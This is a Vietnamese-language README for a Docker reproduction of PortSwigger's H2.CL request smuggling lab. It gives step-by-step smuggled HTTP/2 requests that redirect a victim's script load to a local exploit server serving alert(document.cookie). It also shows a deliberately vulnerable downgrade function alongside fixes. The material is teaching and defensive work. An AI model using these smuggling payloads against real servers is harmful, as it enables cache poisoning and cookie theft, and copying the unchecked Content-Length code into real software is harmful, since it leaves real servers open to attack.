# Lab: H2.CL request smuggling (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python + front-end HTTP/2 thật + Docker)
>
> **Format lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** smuggle một `Content-Length` giả mạo lệch (mismatch) qua quá trình downgrade (hạ cấp) HTTP/2 → HTTP/1.1 để trình duyệt nạn nhân tải một file JavaScript độc hại từ exploit server (gọi `alert(document.cookie)`).
> **Lưu ý:** solution dự kiến yêu cầu kỹ thuật HTTP/1.1; hãy đổi giao thức trong client của bạn.

Bản tái hiện thực hành, white-box: front-end của chúng ta là một **server HTTP/2 thật** (hyper-h2) hạ cấp (downgrade) request xuống HTTP/1.1 — và nó copy header `Content-Length` **nguyên văn**, không bao giờ đối chiếu với các DATA frames thực tế. Đó chính là desync H2.CL (mất đồng bộ khung request kiểu H2.CL).

---

## 1. Chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Vai trò |
|---|---|---|
| `frontend` | chỉ HTTP/2 (h2c, plaintext) trên **:3600** | **Downgrade H2 → H1, copy CL nguyên văn** |
| `backend` | nội bộ (`backend:3001`) | origin HTTP/1.1 với sink redirect `/resources` |
| `exploit-server` | http://127.0.0.1:8894 | phục vụ `/resources` → `alert(document.cookie)` |

Client phải nói **HTTP/2** (không TLS). Dùng test `h2`, hoặc đặt giao thức là HTTP/2 trong tool của bạn. Xem test để có một client hoạt động được:

```bash
python tests/verify_h2cl.py        # chạy với Python đã cài `h2`
```

```bash
docker compose logs -f backend     # xem desync xảy ra
```

---

## 2. Thử thách

HTTP/2 không đóng khung bằng Content-Length; nó dùng DATA frames. Nhưng header
`Content-Length` vẫn có thể xuất hiện trên một request HTTP/2. Front-end của
chúng ta:

1. nhận request H2 (headers + DATA frames),
2. **hạ cấp (downgrade)** nó xuống HTTP/1.1: copy mọi header, kể cả
   `Content-Length: 0`, rồi nối DATA frames vào làm body.

Back-end khi đó thấy:

```
POST / HTTP/1.1
Host: …
Content-Length: 0          ← copy nguyên văn (không bao giờ đối chiếu với DATA)

GET /hopefully404 HTTP/1.1 ← các DATA frames trở thành request kế tiếp
Foo: x
```

Vì `Content-Length: 0`, back-end coi request kết thúc ngay sau headers và xử lý
DATA như **đầu của request kế tiếp** trên cùng connection keep-alive. Chỉ cần
một `Content-Length` trông bình thường — nhưng sai so với body thực tế — là đủ.

| Server | Đóng khung request bằng | Kết quả |
|---|---|---|
| front-end (H2) | DATA frames | ranh giới request tại END_STREAM |
| front-end (H1 downgrade) | header `Content-Length` được copy | ranh giới request tại CL |
| back-end (H1) | `Content-Length: 0` | ranh giới **ngay sau headers** → body trở thành request kế |

---

## 3. Giải từng bước (bám sát solution chính thức, trên host local)

### Bước 1 — xác nhận desync

Gửi một `POST /` HTTP/2 với `Content-Length: 0` và một DATA stream chứa một
request bị smuggle hoàn chỉnh:

```
POST / HTTP/2
Host: academy.lvh.me:3600
Content-Length: 0

GET /hopefully404 HTTP/1.1
Host: academy.lvh.me:3600
Content-Length: 0

```

Rồi một follow-up request trên **cùng connection H2**:

```
GET / HTTP/2
Host: academy.lvh.me:3600
```

Mỗi request *thứ hai* trên connection đó nhận **404 của prefix bị smuggle** —
các byte trong DATA frames đã được back-end thực thi như thể /hopefully404 thay
vì bị bỏ qua. Desync đã được xác nhận.

### Bước 2 — tìm sink redirect

Quan sát: back-end redirect `/resources` → `Location: {scheme}://{Host}/resources/`
dùng **Host header**. Một prefix bị smuggle có thể đặt Host đó thành bất cứ thứ gì.

### Bước 3 — smuggle redirect tới exploit server

```
POST / HTTP/2
Host: academy.lvh.me:3600
Content-Length: 0

GET /resources HTTP/1.1
Host: 127.0.0.1:8894
Content-Length: 0

```

Giờ request `/resources/js/tracking.js` trên cùng connection. Response là
**302 `Location: http://127.0.0.1:8894/resources/`** bị smuggle. Trình duyệt
nạn nhân theo nó và tải `alert(document.cookie)` của exploit như một
JavaScript import.

### Bước 4 — dàn dựng payload

Exploit server đã phục vụ sẵn `/resources` (và
`/resources/js/tracking.js`) với `alert(document.cookie)` dạng
`text/javascript`, giống như "đổi đường dẫn file thành /resources" của lab thật.

Timing: nạn nhân của lab truy cập trang chủ mỗi ~10 giây; connection phải
bị đầu độc *ngay trước khi* trình duyệt nạn nhân import script, nếu không nó
sẽ tải payload mà không thực thi (hãy lặp lại tấn công vài lần).

Transcript thô ([evidence/raw-h2cl-transcript.txt](evidence/raw-h2cl-transcript.txt)) — mẫu từ script test ([tests/verify_h2cl.py](tests/verify_h2cl.py)):

```text
[1] POST / (H2, CL:0, DATA=prefix /hopefully404 bị smuggle hoàn chỉnh) -> 404
    follow-up GET / -> 404   (kỳ vọng 404 = desync đã xác nhận)
[2] POST / (DATA='GET /resources Host:127.0.0.1:8894') -> 404
    follow-up GET /resources/js/tracking.js -> 302  (redirect tới exploit)
[3] exploit server /resources -> 200 alert(document.cookie)
```

---

## 4. White-box: code lỗ hổng trông thế nào

Mọi thứ nằm trong [`frontend.py`](frontend.py), [`backend.py`](backend.py) và
[`http_io.py`](http_io.py).

**Downgrade copy Content-Length nguyên văn** (`frontend.py` → `downgrade`):

```python
req = f"{method} {path} HTTP/1.1\r\nHost: {host}\r\n"
for name, value in h1:
    req += f"{name}: {value}\r\n"     # includes "content-length: 0" as-received
return req.encode("latin-1") + b"\r\n" + body   # → DATA frames become the body
```

Không có sự đối chiếu độ dài nào: một request H2 khai báo `Content-Length: 0`
trong khi `send_data()` mang một prefix bị smuggle sẽ được downgrade thành
request H1 "không có body" với các byte bị smuggle nối ở sau. Back-end
(`http_io.py` → `read_body`) đọc CL byte → 0 → để các byte nằm lại buffer →
chúng trở thành request kế tiếp.

> hyper-h2 bình thường **từ chối** một Content-Length mâu thuẫn với các DATA
> frames (RFC 9113). Front-end của lab thật thì không — vì vậy bản build này
> vô hiệu hóa kiểm tra đó bằng một comment đánh dấu `VULNERABLE`… xem
> `frontend.py` để biết chính xác bản vá hai dòng. Đó là điều khiến lab
> trung thành với mô tả "ambiguous length" (độ dài mơ hồ).

**Sink redirect (điểm dẫn tới hậu quả)** (`backend.py` → `GET /resources`):

```python
return http_response(302, {"Location": f"{SCHEME}://{host}/resources/", ...})
```

**Luồng dữ liệu tấn công:**

```
attacker (H2)                          frontend (H2→H1)
   │  POST / :content-length: 0         downgrade() copy CL nguyên văn,
   │  +DATA("GET /resources Host:…")    nối DATA làm body H1
   ▼
backend (H1)
   │  đọc CL → 0 byte → trả 404 (cho POST)
   │  prefix bị smuggle "GET /resources Host:127.0.0.1:8894" trong buffer = REQUEST KẾ
   ▼
   │  302 Location: http://127.0.0.1:8894/resources/
   ▼  (bị gán nhầm cho request kế của nạn nhân trên cùng connection)
victim: GET /resources/js/tracking.js → 302 → script exploit → alert(document.cookie)
```

Khai thác cần ba điều kiện:

```text
Front-end hạ cấp H2→H1 và copy Content-Length nguyên văn (không đối chiếu)
        +
Back-end đóng khung theo Content-Length (bỏ qua các byte thừa = request kế)
        +
Tái sử dụng connection HTTP/1.1 kiểu cũ (keep-alive) khiến desync lan tiếp
        =
Một request H2 mơ hồ đầu độc request kế tiếp trên cùng connection
```

---

## 5. Ghi chú & trung thực

- **Đây không phải CL.TE.** Cả hai phía đều dùng Content-Length; sự lệch nằm
  giữa những gì *DATA frames HTTP/2* chứa và những gì *header Content-Length
  sau downgrade* khai báo. H2.CL là một lớp desync (mất đồng bộ khung request)
  riêng của nó.
- **Độ nghiêm ngặt của hyper-h2.** Thư viện `h2` xác thực Content-Length như
  một HTTP/2 stack chuẩn mực. Front-end của lab thì cố tình không làm vậy,
  nên bản local tắt xác thực đó để tái hiện đúng hành vi được mô tả — đây là
  một "front-end lỗ hổng" trung thành, không phải hack lab.
- **Một upstream dùng chung duy nhất cho mỗi connection H2** giữ desync có
  tính quyết định: các byte bị smuggle được tiêu thụ bởi follow-up request trên
  cùng connection, y hệt lab thật.

---

## 6. Cách khắc phục

| Tầng | Hành vi lỗ hổng | Khắc phục |
|---|---|---|
| Downgrade | copy Content-Length nguyên văn từ header H2 | tính lại độ dài từ các DATA frames thực tế (hoặc bỏ hẳn CL cho H2) |
| Xác thực front-end | không đối chiếu độ dài header với độ dài body | xác thực request H2 theo RFC 9113 trước khi forward |
| Back-end | tin Content-Length, để các byte thừa trong buffer | đọc hoặc đóng body theo RFC 7230 §3.3.3 |
| Tái sử dụng connection | một upstream connection dùng chung cho các request tuần tự | đóng/rekey connection, hoặc khớp response với request |

---

## 7. Checklist học tập

- [ ] Giải thích vì sao `Content-Length: 0` trên một request HTTP/2 trở thành một request H1 không có body.
- [ ] Giải thích vì sao các DATA frames sau đó bị parse thành request *kế tiếp* (kiểu CL.0 ở tầng H1).
- [ ] Tái hiện desync (follow-up nhận 404 bị smuggle).
- [ ] Redirect follow-up tới exploit server (Host bị smuggle).
- [ ] Xác nhận yêu cầu về timing (đầu độc ngay trước khi nạn nhân import).

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../README.md). Nguồn: PortSwigger Web Security Academy — [H2.CL request smuggling](https://portswigger.net/web-security/request-smuggling/http2/lab-h2-cl-request-smuggling).*